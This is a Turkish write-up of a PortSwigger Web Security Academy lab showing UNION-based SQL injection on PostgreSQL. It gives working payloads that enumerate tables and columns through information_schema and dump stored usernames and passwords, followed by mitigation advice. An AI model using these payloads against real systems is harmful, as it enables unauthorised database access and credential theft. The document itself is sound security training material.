# SQL Injection: Veritabanı İçeriğini Listeleme (Non-Oracle / PostgreSQL)
**Platform:** PortSwigger Web Security Academy | **Zorluk:** Practitioner

## Özet
Ürün kategorisi filtresindeki `category` parametresi üzerinden UNION attack ile veritabanı şeması keşfedildi, kullanıcı tablosu bulundu ve `administrator` kullanıcısının parolası elde edilerek giriş yapıldı.

## Zafiyet ve Tespit
Kategori filtresi isteği Burp Suite ile yakalandı (`GET /filter?category=Lifestyle`). Arka plandaki sorgunun şuna benzediği varsayıldı:

```
SELECT * FROM products WHERE category = 'Lifestyle' AND released = 1
```

Kolon sayısı ve text kolonları aşağıdaki payload ile doğrulandı:

```
'+UNION+SELECT+'abc','def'--
```

Response'da "abc"/"def" değerleri görüldü, sorgunun 2 kolon döndürdüğü ve her ikisinin de text kabul ettiği doğrulandı.

## Payload

**1. Veritabanındaki tabloları listeleme:**
```
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```
Dönen tablo isimleri arasında `pg_` ön ekli sistem tabloları (`pg_language`, `pg_collation` vb.) görüldü, bu da veritabanının **PostgreSQL** olduğunu gösterdi. Kullanıcı verisini tutan tablo olarak `users_mdzsau` tespit edildi.

**2. Tablonun kolonlarını listeleme:**
```
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_mdzsau'--
```
Bu sorgu sonucunda `username_itgcuf` ve `password_tmbmit` kolonları bulundu.

**3. Kullanıcı adı ve parolaları çekme:**
```
'+UNION+SELECT+username_itgcuf,+password_tmbmit+FROM+users_mdzsau--
```
Bu sorgu ile tablodaki tüm kullanıcı adı/parola çiftleri response'a döküldü. `administrator` kullanıcısının parolası olarak `hf3hlkcf8l9lamnf1pi7` elde edildi.

Elde edilen parola ile `administrator` kullanıcısı olarak giriş yapıldı ve lab çözüldü.

## Etki ve Önlem
**Etki:** Saldırgan, `information_schema` üzerinden veritabanı şemasını tamamen keşfedebilir ve hassas tabloları (kullanıcı adı/parola tutan tablolar dahil) doğrudan okuyabilir. Bu, tüm kullanıcı hesaplarının ele geçirilmesine yol açabilir.
**Önlem:** Parametreli sorgu kullanmak, veritabanı kullanıcısına en az yetki prensibini uygulamak (`information_schema` gibi sistem tablolarına erişimi kısıtlamak), parolaları düz metin yerine güçlü hash algoritmalarıyla (bcrypt, argon2) saklamak.
**Araçlar:** Burp Suite (Proxy, Repeater)
